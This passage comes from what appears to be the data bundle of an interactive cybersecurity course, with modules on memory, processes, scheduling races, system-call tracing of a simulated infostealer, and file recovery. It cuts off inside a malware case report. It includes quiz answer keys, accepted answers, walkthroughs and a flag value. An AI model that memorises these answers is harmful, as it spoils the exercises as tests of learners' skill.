`,lessonHtml:`<h2>What you&#39;ll learn</h2>
<ul>
<li>How variables look in raw memory</li>
<li>How each program gets its own private memory</li>
<li>How one missing check can hand over a computer</li>
</ul>
<h2>Memory is a long street</h2>
<p>RAM is a row of numbered boxes, one byte each. The number is the <strong>address</strong>. A variable is one or more boxes with a type that says how to read them. A <strong>pointer</strong> is a box that holds another address.</p>
<h2>Stack and heap</h2>
<p>Each running program has areas with different jobs:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Area</th>
<th>Holds</th>
<th>Grows when</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Code</strong></td>
<td>The instructions</td>
<td>Never</td>
</tr>
<tr>
<td><strong>Data</strong></td>
<td>Global variables</td>
<td>Never</td>
</tr>
<tr>
<td><strong>Heap</strong></td>
<td>Things made while running, like an open document</td>
<td>The program asks for memory</td>
</tr>
<tr>
<td><strong>Stack</strong></td>
<td>Local variables, and where to return to after each function</td>
<td>A function is called</td>
</tr>
</tbody></table></div>
<h2>Virtual memory</h2>
<p>Programs never see real RAM addresses. They use <strong>virtual</strong> ones, and the CPU translates each through a <strong>page table</strong>:</p>
<p><code>0x00403A10</code> → page <code>00403</code>, offset <code>A10</code> → frame <code>001F2</code> → <code>0x001F2A10</code></p>
<p>A page is 4 KB, so the offset is always the last three hex digits. This gives every program its own private view. It also lets the kernel mark pages as read-only or not executable, and move quiet pages to disk (<strong>swap</strong>).</p>
<h2>Buffer overflow</h2>
<p>A <strong>buffer</strong> is a fixed amount of space for data. <code>char name[16]</code> has room for 15 letters and an end marker. If the program copies whatever arrives, letter 17 lands in the next variable. A few more reach the <strong>return address</strong>.</p>
<p>This has been a top cause of serious break-ins since the 1988 Morris worm. Defences today:</p>
<ul>
<li><strong>Check lengths.</strong> Use <code>fgets</code>, not <code>gets</code>. Or use a language that checks for you, such as Rust, Go, Java or Python.</li>
<li><strong>Stack canaries.</strong> A secret value in front of the return address. If it changes, the program stops.</li>
<li><strong>DEP / NX.</strong> Data pages cannot be run as code.</li>
<li><strong>ASLR.</strong> Load things at random addresses, so attackers cannot guess where to jump.</li>
</ul>
<h2>Further reading</h2>
<ul>
<li><a href="https://cwe.mitre.org/data/definitions/121.html" target="_blank" rel="noopener noreferrer">CWE-121: Stack-based Buffer Overflow</a></li>
<li><a href="https://cwe.mitre.org/data/definitions/242.html" target="_blank" rel="noopener noreferrer">CWE-242: Use of Inherently Dangerous Function</a></li>
</ul>
`,module:"01-how-computers-work"},{schema_version:1,id:"06-processes",title:"Processes and the task manager",summary:"Read a live process list like an analyst, follow who started what, and learn which ones never to touch.",track:"core",difficulty:"beginner",estimated_minutes:20,tags:["processes","process-tree","startup"],objectives:["Explain what a process is","Follow parents and children","Tell a normal system process from an odd one"],standards:{mitre_attack:["T1057","T1547.001"],nist:["SP 800-61r3"]},lesson:"lesson.md",desktop:{machine:"ws",apps:["taskmgr","files"],open:["taskmgr"]},checks:[{id:"count",title:"How many copies of svchost.exe are running?",detail:"Use the filter box.",type:"answer_submitted",prompt:"Copies",accept:["8","eight"],titleHtml:"How many copies of svchost.exe are running?",detailHtml:"Use the filter box."},{id:"loc",title:"Open the details of one and find the folder it runs from",detail:"The last folder name is enough.",type:"answer_submitted",prompt:"Folder",accept:["System32","/system32\\\\?$/","/windows\\\\system32/"],titleHtml:"Open the details of one and find the folder it runs from",detailHtml:"The last folder name is enough."},{id:"tree",title:"Show the processes as a tree",type:"simulated_state",condition:"tm.tree-view",titleHtml:"Show the processes as a tree"},{id:"parent",title:"Which process started the browser?",detail:"Not another browser.exe.",type:"answer_submitted",prompt:"Parent process",accept:["explorer.exe","explorer"],titleHtml:"Which process started the browser?",detailHtml:"Not another browser.exe."},{id:"end",title:"End the music player",detail:"It is called tunes.exe.",type:"simulated_state",condition:"tm.ended:tunes.exe",titleHtml:"End the music player",detailHtml:"It is called tunes.exe."},{id:"start",title:"Stop its helper from starting with the computer",type:"simulated_state",condition:"startup.off:Tunes helper == true",titleHtml:"Stop its helper from starting with the computer"},{id:"guard",title:"The antivirus is running, but something about it is wrong. What?",detail:"Read the description in its details. How many days old is it?",type:"answer_submitted",prompt:"Days since the last update",accept:["214","214 days"],titleHtml:"The antivirus is running, but something about it is wrong. What?",detailHtml:"Read the description in its details. How many days old is it?"}],flags:[],hints:[{unlocks_after_seconds:40,cost_points:5,text:"Type svchost in the filter box and count the rows.",html:"Type svchost in the filter box and count the rows."},{unlocks_after_seconds:90,cost_points:5,text:"Double-click a process to open its details. The line Started by names the parent.",html:"Double-click a process to open its details. The line Started by names the parent."},{unlocks_after_seconds:140,cost_points:5,text:"Start-up apps is the third tab at the top of Task Manager.",html:"Start-up apps is the third tab at the top of Task Manager."}],quiz:[{id:"q1",prompt:"What is the difference between a program and a process?",options:["None","A program is a file and a process is that program running","A process is smaller","Programs run faster"],correct:1,explanation:"One program can run as many processes. The browser does this for every tab.",promptHtml:"What is the difference between a program and a process?",optionsHtml:["None","A program is a file and a process is that program running","A process is smaller","Programs run faster"],explHtml:"One program can run as many processes. The browser does this for every tab."},{id:"q2",prompt:"A word processor starts a command shell with no window. What should you think?",options:["The computer needs more RAM","The shell is broken","Normal","That is odd. Look closer"],correct:3,explanation:"Documents do not need a shell. An odd parent and child pair is one of the best warning signs there is.",promptHtml:"A word processor starts a command shell with no window. What should you think?",optionsHtml:["The computer needs more RAM","The shell is broken","Normal","That is odd. Look closer"],explHtml:"Documents do not need a shell. An odd parent and child pair is one of the best warning signs there is."},{id:"q3",prompt:"Where should a real svchost.exe live?",options:["The user's AppData folder","Downloads","C:\\Windows\\System32","Anywhere"],correct:2,explanation:"The right name in the wrong place is a classic disguise.",promptHtml:"Where should a real svchost.exe live?",optionsHtml:["The user&#39;s AppData folder","Downloads","C:\\Windows\\System32","Anywhere"],explHtml:"The right name in the wrong place is a classic disguise."},{id:"q4",prompt:"Why does a browser use many processes?",options:["To look busy","To save memory","So one bad tab cannot crash or spy on the others","By mistake"],correct:2,explanation:"Separate processes cannot read each other's memory. It costs memory and buys safety.",promptHtml:"Why does a browser use many processes?",optionsHtml:["To look busy","To save memory","So one bad tab cannot crash or spy on the others","By mistake"],explHtml:"Separate processes cannot read each other&#39;s memory. It costs memory and buys safety."}],walk:`<ol>
<li>Type svchost in the filter box: 8 rows.</li>
<li>Double-click one. The file is in C:\\Windows\\System32.</li>
<li>Clear the filter and tick Show as a tree. The first browser.exe hangs under explorer.exe.</li>
<li>Select tunes.exe and press End process.</li>
<li>Open Start-up apps and turn off Tunes helper.</li>
<li>Open the details of harbourguard.exe: last updated 214 days ago.</li>
</ol>
`,lessonHtml:`<h2>What you&#39;ll learn</h2>
<ul>
<li>What a process is and what it owns</li>
<li>How to read a process list without panicking</li>
<li>The three questions analysts ask about any process</li>
</ul>
<h2>Program or process?</h2>
<p>A <strong>program</strong> is a file on disk. A <strong>process</strong> is that program running. It has:</p>
<ul>
<li>a <strong>process ID</strong> (PID), a number that is unique while it runs</li>
<li>its own private memory</li>
<li>one or more <strong>threads</strong>, the parts that actually run on a core</li>
<li>open files and network connections</li>
<li>a <strong>user</strong> it runs as, which decides what it may touch</li>
<li>a <strong>parent</strong>, the process that started it</li>
</ul>
<h2>The family tree</h2>
<p>Processes start other processes, so they form a tree. When you double-click an icon, the desktop (<code>explorer.exe</code>) is the parent. Background services all hang under <code>services.exe</code>.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Process</th>
<th>Normal parent</th>
<th>Normal place</th>
</tr>
</thead>
<tbody><tr>
<td><code>services.exe</code></td>
<td><code>wininit.exe</code></td>
<td><code>C:\\Windows\\System32</code></td>
</tr>
<tr>
<td><code>svchost.exe</code></td>
<td><code>services.exe</code></td>
<td><code>C:\\Windows\\System32</code></td>
</tr>
<tr>
<td><code>lsass.exe</code></td>
<td><code>wininit.exe</code></td>
<td><code>C:\\Windows\\System32</code>, only ever one</td>
</tr>
<tr>
<td><code>explorer.exe</code></td>
<td>(exited)</td>
<td><code>C:\\Windows</code></td>
</tr>
</tbody></table></div>
<p><code>svchost.exe</code> is a host for services. Having many is normal.</p>
<h2>Three questions</h2>
<p>For any process you do not know:</p>
<ol>
<li><strong>Where</strong> is the file? System names outside System32 are suspicious.</li>
<li><strong>Who</strong> started it? A document that starts a shell is suspicious.</li>
<li><strong>What</strong> is it doing? High CPU, disk or network use for no clear reason is suspicious.</li>
</ol>
<h2>Life and death</h2>
<p>A process can be <strong>running</strong>, <strong>ready</strong> and waiting for a core, or <strong>blocked</strong> and waiting for something like the disk. Ending a process throws away anything it had not saved. End a critical one, such as <code>lsass.exe</code>, and the whole computer stops. Try it here. Do not try it at work.</p>
<h2>Starting by itself</h2>
<p>Programs can ask to start every time you sign in. That is handy for a chat app, and perfect for malware, which needs to survive a restart. Analysts call this <strong>persistence</strong>.</p>
<h2>Further reading</h2>
<ul>
<li><a href="https://attack.mitre.org/techniques/T1057/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK T1057: Process Discovery</a></li>
<li><a href="https://attack.mitre.org/techniques/T1547/001/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK T1547.001: Registry Run Keys / Startup Folder</a></li>
</ul>
`,module:"01-how-computers-work"},{schema_version:1,id:"07-threads-and-scheduling",title:"Threads, scheduling and races",summary:"Be the scheduler, spread work over cores, and lose money to a race condition.",track:"core",difficulty:"intermediate",estimated_minutes:20,tags:["threads","scheduler","race-condition","locks"],objectives:["Compare scheduling rules","Explain why more cores do not always help","Spot and fix a race condition"],standards:{cwe:["CWE-362","CWE-367"]},lesson:"lesson.md",desktop:{machine:"ws",apps:["sched"],open:["sched"]},checks:[{id:"fcfs",title:"Run the processes first come first served",type:"simulated_state",condition:"sched.fcfs",titleHtml:"Run the processes first come first served"},{id:"wait",title:"How long did the mouse click wait before it ran?",type:"answer_submitted",prompt:"Milliseconds",accept:["22","22 ms","22ms"],titleHtml:"How long did the mouse click wait before it ran?"},{id:"rr",title:"Use round robin so that the click starts within 4 ms",type:"simulated_state",condition:"sched.snappy",titleHtml:"Use round robin so that the click starts within 4 ms"},{id:"q1",title:"Set the time slice to 1 ms. How many context switches does it take?",type:"answer_submitted",prompt:"Context switches",accept:["21"],titleHtml:"Set the time slice to 1 ms. How many context switches does it take?"},{id:"bal",title:"Spread the seven threads so no core is above 100%",detail:"Second tab. Drag them between cores.",type:"simulated_state",condition:"sched.balanced",titleHtml:"Spread the seven threads so no core is above 100%",detailHtml:"Second tab. Drag them between cores."},{id:"lost",title:"Run two threads without a lock and lose some deposits",detail:"Third tab.",type:"simulated_state",condition:"race.lost",titleHtml:"Run two threads without a lock and lose some deposits",detailHtml:"Third tab."},{id:"lock",title:"Turn on the lock and get exactly 2000",type:"simulated_state",condition:"race.locked",titleHtml:"Turn on the lock and get exactly 2000"}],flags:[],hints:[{unlocks_after_seconds:30,cost_points:5,text:"Choose a rule and press Run. The table under the chart shows how long each process waited.",html:"Choose a rule and press Run. The table under the chart shows how long each process waited."},{unlocks_after_seconds:80,cost_points:5,text:"A shorter time slice makes the click start sooner, but causes more switching.",html:"A shorter time slice makes the click start sooner, but causes more switching."},{unlocks_after_seconds:130,cost_points:10,text:"One way to balance: video encode alone, page layout with network, physics with audio, search index with spell check.",html:"One way to balance: video encode alone, page layout with network, physics with audio, search index with spell check."}],quiz:[{id:"q1",prompt:"What is a context switch?",options:["Moving to a new network","Saving one thread and loading another so the core can run it","Restarting the computer","Changing the wallpaper"],correct:1,explanation:"Each switch costs a little time in which no real work is done.",promptHtml:"What is a context switch?",optionsHtml:["Moving to a new network","Saving one thread and loading another so the core can run it","Restarting the computer","Changing the wallpaper"],explHtml:"Each switch costs a little time in which no real work is done."},{id:"q2",prompt:"Why did deposits go missing without a lock?",options:["Both threads read the same old balance and one overwrote the other","The number was too big","The bank stole them","The CPU made a mistake"],correct:0,explanation:"Read then change then write is three steps. If another thread gets in between them an update is lost.",promptHtml:"Why did deposits go missing without a lock?",optionsHtml:["Both threads read the same old balance and one overwrote the other","The number was too big","The bank stole them","The CPU made a mistake"],explHtml:"Read then change then write is three steps. If another thread gets in between them an update is lost."},{id:"q3",prompt:"A web shop checks your balance and then takes the money. You send two orders at the same moment. What might happen?",options:["One order is always refused","The shop closes","Both checks pass before either payment is taken","Nothing"],correct:2,explanation:"This is a real attack. It is called a race condition or time of check to time of use.",promptHtml:"A web shop checks your balance and then takes the money. You send two orders at the same moment. What might happen?",optionsHtml:["One order is always refused","The shop closes","Both checks pass before either payment is taken","Nothing"],explHtml:"This is a real attack. It is called a race condition or time of check to time of use."},{id:"q4",prompt:"Two threads each hold a lock the other one needs. What is that called?",options:["Overflow","Balance","Deadlock","Cache miss"],correct:2,explanation:"Both wait forever. Programs avoid it by always taking locks in the same order.",promptHtml:"Two threads each hold a lock the other one needs. What is that called?",optionsHtml:["Overflow","Balance","Deadlock","Cache miss"],explHtml:"Both wait forever. Programs avoid it by always taking locks in the same order."}],walk:`<ol>
<li>Press Run. The mouse click waits 22 ms.</li>
<li>Choose Round robin with a 2 ms slice: the click starts after 2 ms.</li>
<li>Move the slider to 1 ms: 21 context switches.</li>
<li>On Many cores, drag threads until every core is at or under 100%. The totals fit four cores at 80% each.</li>
<li>On Race condition, press Run both threads. Then turn on the lock and run again.</li>
</ol>
`,lessonHtml:`<h2>What you&#39;ll learn</h2>
<ul>
<li>How a few cores run hundreds of programs</li>
<li>Why your mouse still moves during a big backup</li>
<li>How bad timing becomes a security hole</li>
</ul>
<h2>Threads</h2>
<p>A <strong>thread</strong> is one line of work inside a process. Threads in the same process share its memory. That makes working together easy, and stepping on each other&#39;s toes easy too.</p>
<p>A <strong>core</strong> runs one thread at a time. With <strong>hyper-threading</strong>, one core pretends to be two and fills the gaps while a thread waits for memory.</p>
<h2>The scheduler</h2>
<p>Part of the kernel, the <strong>scheduler</strong>, decides who runs next.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Rule</th>
<th>Good at</th>
<th>Bad at</th>
</tr>
</thead>
<tbody><tr>
<td>First come, first served</td>
<td>Simple</td>
<td>Short jobs get stuck behind long ones</td>
</tr>
<tr>
<td>Shortest job first</td>
<td>Best average wait</td>
<td>Long jobs may starve, and it has to guess</td>
</tr>
<tr>
<td>Round robin</td>
<td>Everyone gets a turn soon</td>
<td>Too much switching if the slice is tiny</td>
</tr>
</tbody></table></div>
<p>Real systems mix these and add <strong>priorities</strong>. A clock on the motherboard interrupts the running thread many times a second so the kernel can choose again. This is <strong>preemptive</strong> multitasking: no program can refuse to give up its turn.</p>
<h2>Interrupts</h2>
<p>Devices do not wait for the CPU to ask. A key press or a network packet raises an <strong>interrupt</strong>. The CPU stops, runs a short handler in the kernel, then goes back to work.</p>
<h2>Race conditions</h2>
<p>Adding 1 to a shared number takes three steps: read, add, write. If the scheduler switches threads in the middle, both can read the same old value and one update disappears.</p>
<p>The fix is a <strong>lock</strong> (also called a mutex): only the thread that holds it may touch the data.</p>
<p>Attackers cause races on purpose. Redeem one gift card twice at the same moment. Swap a file between the check and the use. That second one has its own name: <strong>TOCTOU</strong>, time of check to time of use.</p>
<h2>Further reading</h2>
<ul>
<li><a href="https://cwe.mitre.org/data/definitions/362.html" target="_blank" rel="noopener noreferrer">CWE-362: Race Condition</a></li>
<li><a href="https://cwe.mitre.org/data/definitions/367.html" target="_blank" rel="noopener noreferrer">CWE-367: Time-of-check Time-of-use</a></li>
</ul>
`,module:"01-how-computers-work"},{schema_version:1,id:"08-system-calls",title:"Watch a program talk to the kernel",summary:"Trace a free weather app, catch it reading saved passwords, and block it.",track:"core",difficulty:"intermediate",estimated_minutes:20,tags:["system-calls","kernel","tracing","infostealer"],objectives:["Explain user mode and kernel mode","Record and filter system calls","Spot behaviour that does not fit a program"],standards:{mitre_attack:["T1555.003","T1041"],nist:["SP 800-83"]},lesson:"lesson.md",desktop:{machine:"ws",apps:["trace","weather","files"],open:["trace"]},checks:[{id:"on",title:"Start recording system calls",type:"simulated_state",condition:"trace.on",titleHtml:"Start recording system calls"},{id:"run",title:"Open Weather Now while the tracer is recording",type:"simulated_state",condition:"trace.on && app(weather)",titleHtml:"Open Weather Now while the tracer is recording"},{id:"filter",title:"Show only the calls made by weather.exe",type:"simulated_state",condition:"trace.filter == weather.exe",titleHtml:"Show only the calls made by weather.exe"},{id:"file",title:"It reads one file that has nothing to do with weather. Which?",detail:"The file name is enough.",type:"answer_submitted",prompt:"File name",accept:["Saved Logins.db","/saved logins(\\.db)?$/"],titleHtml:"It reads one file that has nothing to do with weather. Which?",detailHtml:"The file name is enough."},{id:"ip",title:"Which address does it then send data to?",detail:"The forecast server is api.weathernow.test. This is a different one.",type:"answer_submitted",prompt:"IP address",accept:["203.0.113.50","203.0.113.50:8443"],titleHtml:"Which address does it then send data to?",detailHtml:"The forecast server is api.weathernow.test. This is a different one."},{id:"block",title:"Block weather.exe from reading that file, then refresh the app",detail:"Select the call and press Block this. Then press Refresh in Weather Now.",type:"simulated_state",condition:"trace.denied-file",titleHtml:"Block weather.exe from reading that file, then refresh the app",detailHtml:"Select the call and press Block this. Then press Refresh in Weather Now."}],flags:[],hints:[{unlocks_after_seconds:40,cost_points:5,text:"Press Start recording first. Then open Weather Now from the desktop or the taskbar. If you were late, press Refresh inside the app.",html:"Press Start recording first. Then open Weather Now from the desktop or the taskbar. If you were late, press Refresh inside the app."},{unlocks_after_seconds:90,cost_points:5,text:"Choose weather.exe in the program list. Read the Target column of every ReadFile line.",html:"Choose weather.exe in the program list. Read the Target column of every ReadFile line."},{unlocks_after_seconds:140,cost_points:10,text:"Saved Logins.db belongs to the browser. Select that line and press Block this. The stolen data goes to 203.0.113.50.",html:"Saved Logins.db belongs to the browser. Select that line and press Block this. The stolen data goes to 203.0.113.50."}],quiz:[{id:"q1",prompt:"Why must a program ask the kernel to open a file?",options:["Because files are far away","It does not have to","To be polite","So the kernel can check permissions and protect everyone else"],correct:3,explanation:"In user mode a program cannot touch hardware directly. Every request passes one gate and that gate can say no.",promptHtml:"Why must a program ask the kernel to open a file?",optionsHtml:["Because files are far away","It does not have to","To be polite","So the kernel can check permissions and protect everyone else"],explHtml:"In user mode a program cannot touch hardware directly. Every request passes one gate and that gate can say no."},{id:"q2",prompt:"What is a system call?",options:["A restart","A crash report","A request from a program to the kernel","A phone call to support"],correct:2,explanation:"Opening files and sending data and starting programs all go through system calls.",promptHtml:"What is a system call?",optionsHtml:["A restart","A crash report","A request from a program to the kernel","A phone call to support"],explHtml:"Opening files and sending data and starting programs all go through system calls."},{id:"q3",prompt:"Why is tracing useful even when you cannot read a program's code?",options:["It shows the source code","It makes the program faster","It shows what the program does whatever it claims","It removes viruses"],correct:2,explanation:"Behaviour is hard to hide. This is how sandboxes and endpoint security tools work.",promptHtml:"Why is tracing useful even when you cannot read a program&#39;s code?",optionsHtml:["It shows the source code","It makes the program faster","It shows what the program does whatever it claims","It removes viruses"],explHtml:"Behaviour is hard to hide. This is how sandboxes and endpoint security tools work."},{id:"q4",prompt:"The weather app ran as Mira. Why could it read her browser's passwords?",options:["Weather apps are always trusted","It guessed her password","Programs normally run with all the rights of the user who started them","The kernel was broken"],correct:2,explanation:"That is why least privilege and app sandboxes and separate accounts matter.",promptHtml:"The weather app ran as Mira. Why could it read her browser&#39;s passwords?",optionsHtml:["Weather apps are always trusted","It guessed her password","Programs normally run with all the rights of the user who started them","The kernel was broken"],explHtml:"That is why least privilege and app sandboxes and separate accounts matter."}],walk:`<ol>
<li>Press Start recording.</li>
<li>Open Weather Now.</li>
<li>In the tracer, choose weather.exe in the program list.</li>
<li>Scroll through. It reads <code>...\\Tidebrowser\\User Data\\Saved Logins.db</code>, then connects to 203.0.113.50:8443.</li>
<li>Select the ReadFile line for Saved Logins.db and press Block this.</li>
<li>Press Refresh in Weather Now. The read now shows ACCESS DENIED, and nothing is sent.</li>
</ol>
`,lessonHtml:`<h2>What you&#39;ll learn</h2>
<ul>
<li>The line between programs and the operating system</li>
<li>How to see everything a program does</li>
<li>How analysts catch a program that lies</li>
</ul>
<h2>Two modes</h2>
<p>The CPU runs code in one of two modes:</p>
<ul>
<li><strong>User mode.</strong> Your programs. They can use their own memory and nothing else.</li>
<li><strong>Kernel mode.</strong> The operating system. It can touch everything.</li>
</ul>
<p>A program that wants to open a file, send data or start another program must ask. That request is a <strong>system call</strong>. The CPU switches to kernel mode, the kernel checks the rights of the user, does the work, and switches back.</p>
<p>Because every request goes through one gate, that gate is the perfect place to watch.</p>
<h2>What the operating system does</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Job</th>
<th>Examples</th>
</tr>
</thead>
<tbody><tr>
<td>Processes and threads</td>
<td>Start, stop, schedule</td>
</tr>
<tr>
<td>Memory</td>
<td>Hand it out, keep programs apart</td>
</tr>
<tr>
<td>Files</td>
<td>Names, folders, permissions</td>
</tr>
<tr>
<td>Devices</td>
<td>Drivers for the screen, keyboard, network card</td>
</tr>
<tr>
<td>Network</td>
<td>Connections, ports, packets</td>
</tr>
<tr>
<td>Security</td>
<td>Users, rights, logging</td>
</tr>
</tbody></table></div>
<h2>Tracing</h2>
<p>A tracer records each call: who made it, what they asked for, and what happened. On Linux the classic tool is <code>strace</code>. On Windows it is Process Monitor. Security products do the same thing all day and call it <strong>EDR</strong>, endpoint detection and response.</p>
<p>The skill is filtering. A quiet computer makes thousands of calls a second. Narrow it to one program, then ask one question: <em>does this fit what the program is for?</em></p>
<h2>Infostealers</h2>
<p>The app in this lab copies a common kind of malware, the <strong>infostealer</strong>. It does something useful so you keep it, and quietly reads browser passwords, cookies and wallets. The theft takes about a second.</p>
<h2>Further reading</h2>
<ul>
<li><a href="https://attack.mitre.org/techniques/T1555/003/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK T1555.003: Credentials from Web Browsers</a></li>
<li><a href="https://strace.io/" target="_blank" rel="noopener noreferrer">strace</a></li>
</ul>
`,module:"01-how-computers-work"},{schema_version:1,id:"09-disks-and-files",title:"Deleted is not gone",summary:"Look under the file system, bring back a deleted file block by block, then destroy it properly.",track:"core",difficulty:"intermediate",estimated_minutes:20,tags:["storage","file-systems","forensics","data-recovery"],objectives:["Explain partitions blocks and file systems","Recover a deleted file","Erase data so it stays erased"],standards:{mitre_attack:["T1070.004"],nist:["SP 800-88r2"]},lesson:"lesson.md",desktop:{machine:"ws",apps:["disk"],open:["disk"]},checks:[{id:"efi",title:"Which partition does the firmware read first?",detail:"Click the partitions at the top.",type:"answer_submitted",prompt:"Partition name",accept:["EFI","EFI system","/^efi( system)?( partition)?$/","ESP"],titleHtml:"Which partition does the firmware read first?",detailHtml:"Click the partitions at the top."},{id:"del",title:"Delete payroll-notes.txt and empty the recycle bin",type:"simulated_state",condition:"disk.deleted:payroll-notes.txt",titleHtml:"Delete payroll-notes.txt and empty the recycle bin"},{id:"rec",title:"Bring the file back from its three blocks",detail:"Red hatched squares. Read them, add them in the right order, then rebuild.",type:"simulated_state",condition:"disk.recovered",titleHtml:"Bring the file back from its three blocks",detailHtml:"Red hatched squares. Read them, add them in the right order, then rebuild."},{id:"flag",title:"Read the archive password in the recovered file",type:"flag_submitted",flag_id:"flag-1",titleHtml:"Read the archive password in the recovered file"},{id:"wipe",title:"Overwrite the free space",type:"simulated_state",condition:"disk.wiped",titleHtml:"Overwrite the free space"},{id:"no",title:"Try to rebuild it again and fail",type:"simulated_state",condition:"disk.norecover",titleHtml:"Try to rebuild it again and fail"}],flags:[{id:"flag-1",value:"SHELLSCHOOL{deleted_is_not_gone}",points:100,awarded_for:"Recovering a deleted file from raw blocks"}],hints:[{unlocks_after_seconds:40,cost_points:5,text:"Point at a file in the list to light up its blocks. Payroll notes uses three, spread over the disk.",html:"Point at a file in the list to light up its blocks. Payroll notes uses three, spread over the disk."},{unlocks_after_seconds:90,cost_points:5,text:"Read each block. One starts with a title. One ends with END OF FILE. The third goes between them.",html:"Read each block. One starts with a title. One ends with END OF FILE. The third goes between them."},{unlocks_after_seconds:150,cost_points:10,text:"The order is block 141, block 38, block 207.",html:"The order is block 141, block 38, block 207."}],quiz:[{id:"q1",prompt:"What happens when you empty the recycle bin?",options:["The file moves to another disk","The data is overwritten with zeros","The disk is formatted","The file system forgets the name and marks the blocks as free"],correct:3,explanation:"The contents stay until something else is written in the same place.",promptHtml:"What happens when you empty the recycle bin?",optionsHtml:["The file moves to another disk","The data is overwritten with zeros","The disk is formatted","The file system forgets the name and marks the blocks as free"],explHtml:"The contents stay until something else is written in the same place."},{id:"q2",prompt:"Your disk has a crypto key you must destroy. What is the most reliable way on an SSD?",options:["Rename it","Delete it","Use full disk encryption from the start, then erase the key","Defragment"],correct:2,explanation:"An SSD moves data around by itself so overwriting may miss copies. Without the key encrypted data is noise.",promptHtml:"Your disk has a crypto key you must destroy. What is the most reliable way on an SSD?",optionsHtml:["Rename it","Delete it","Use full disk encryption from the start, then erase the key","Defragment"],explHtml:"An SSD moves data around by itself so overwriting may miss copies. Without the key encrypted data is noise."},{id:"q3",prompt:"What does a file system do?",options:["Speeds up the CPU","Cools the disk","Removes viruses","Keeps track of which blocks belong to which file"],correct:3,explanation:"Names, folders, sizes, dates and permissions all live there.",promptHtml:"What does a file system do?",optionsHtml:["Speeds up the CPU","Cools the disk","Removes viruses","Keeps track of which blocks belong to which file"],explHtml:"Names, folders, sizes, dates and permissions all live there."}],walk:`<ol>
<li>Click the partitions. EFI system holds the boot loader.</li>
<li>Press × beside payroll-notes.txt, then Empty recycle bin.</li>
<li>Click the red hatched squares. Add block 141, then 38, then 207. Press Rebuild file.</li>
<li>Copy the password from the text.</li>
<li>Press Overwrite free space.</li>
<li>Press Rebuild file again. There is nothing left.</li>
</ol>
`,lessonHtml:`<h2>What you&#39;ll learn</h2>
<ul>
<li>What a disk looks like below the folders</li>
<li>Why deleted files can come back</li>
<li>How to make sure they do not</li>
</ul>
<h2>From disk to file</h2>
<ol>
<li>A <strong>disk</strong> is a long row of numbered <strong>blocks</strong>, usually 4 KB each.</li>
<li>A <strong>partition</strong> is a range of blocks with its own purpose. The list of partitions is the <strong>partition table</strong>: GPT on modern machines, MBR on old ones.</li>
<li>A <strong>file system</strong> lives inside a partition and remembers which blocks belong to which file. NTFS on Windows, ext4 on Linux, APFS on Macs, FAT32 on USB sticks and the EFI partition.</li>
</ol>
<p>A file does not have to be in one piece. When its blocks are spread out, it is <strong>fragmented</strong>. On a spinning hard disk that is slow, because the arm has to move.</p>
<h2>Hard disk or SSD</h2>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th>Hard disk</th>
<th>SSD</th>
</tr>
</thead>
<tbody><tr>
<td>Works with</td>
<td>Spinning plates and a moving arm</td>
<td>Flash chips, nothing moves</td>
</tr>
<tr>
<td>Random read</td>
<td>About 8 ms</td>
<td>About 0.08 ms</td>
</tr>
<tr>
<td>Deleted data</td>
<td>Often stays for months</td>
<td>Often cleared soon by <strong>TRIM</strong></td>
</tr>
<tr>
<td>Overwriting</td>
<td>Works</td>
<td>Unreliable, because the drive moves data to spread the wear</td>
</tr>
</tbody></table></div>
<p>This lab uses a hard disk.</p>
<h2>What deleting does</h2>
<p>Overwriting a big file takes time, so the system skips it. It removes the <strong>entry</strong> and marks the blocks as free. Until something new is written there, the old bytes remain. <strong>Carving</strong> is the art of putting them back together without the file system&#39;s help. Forensic analysts do it every day.</p>
<h2>Erasing properly</h2>
<ul>
<li><strong>Encrypt the whole disk</strong> from day one: BitLocker, FileVault or LUKS. Lose the key and the data is gone.</li>
<li>On hard disks, <strong>overwrite</strong> the free space.</li>
<li>On SSDs, use the drive&#39;s own <strong>secure erase</strong>.</li>
<li>For real secrets, destroy the drive. NIST has a guide for choosing.</li>
</ul>
<h2>Further reading</h2>
<ul>
<li><a href="https://csrc.nist.gov/pubs/sp/800/88/r2/final" target="_blank" rel="noopener noreferrer">NIST SP 800-88 Rev. 2: Guidelines for Media Sanitization</a></li>
<li><a href="https://attack.mitre.org/techniques/T1070/004/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK T1070.004: File Deletion</a></li>
</ul>
`,module:"01-how-computers-work"},{schema_version:1,id:"10-the-slow-laptop",title:"Case file: the slow laptop",summary:"Mira's laptop is hot, loud and slow. Use everything you have learned to find out why.",track:"core",difficulty:"intermediate",estimated_minutes:35,tags:["incident-response","malware","capstone"],objectives:["Run a small investigation from start to finish","Remove malware so it does not come back","Write a clear report"],standards:{mitre_attack:["T1496","T1036.005","T1547.001","T1204.002","T1059.001"],nist:["SP 800-61r3"]},lesson:"lesson.md",desktop:{machine:"ws",world:{infected:!0},apps:["taskmgr","files","hex","trace","report","editor"],open:["taskmgr"],notify:{title:"Ticket 2291: laptop very slow",body:"From Mira: the fan has been screaming since I opened an invoice this morning. Can you look?"}},report:{title:"Incident report, ticket 2291",intro:"Fill in what you found. Every answer is somewhere on this computer.",fields:[{label:"Name of the malicious process",accept:["svch0st.exe","svch0st"],wrong:"Look very closely at the letters. System names use the letter o."},{label:"Process that started it",accept:["powershell.exe","powershell"],wrong:"Open its details and read Started by."},{label:"Document program at the top of that chain",accept:["docwriter.exe","docwriter"],wrong:"Now open the details of the parent."},{label:"Folder it runs from",help:"The last folder name is enough.",accept:["Updater","/roaming\\\\updater\\\\?$/"],wrong:"Use Open file location."},{label:"Server it talks to",help:"Look inside the program or beside it.",accept:["203.0.113.50","203.0.113.50:3333","/203\\.0\\.113\\.50/"],wrong:"There is a config file in the same folder. The Hex Viewer also shows it."},{label:"How it survives a restart",options:["A scheduled task","A start-up entry called System Updater","A changed boot order","It does not"],accept:["A start-up entry called System Updater"],wrong:"Check the third tab in Task Manager."},{label:"What it was doing",options:["Encrypting files for ransom","Mining cryptocurrency","Sending spam","Updating the system"],accept:["Mining cryptocurrency"],wrong:"Think about pool, user=wallet and threads in its 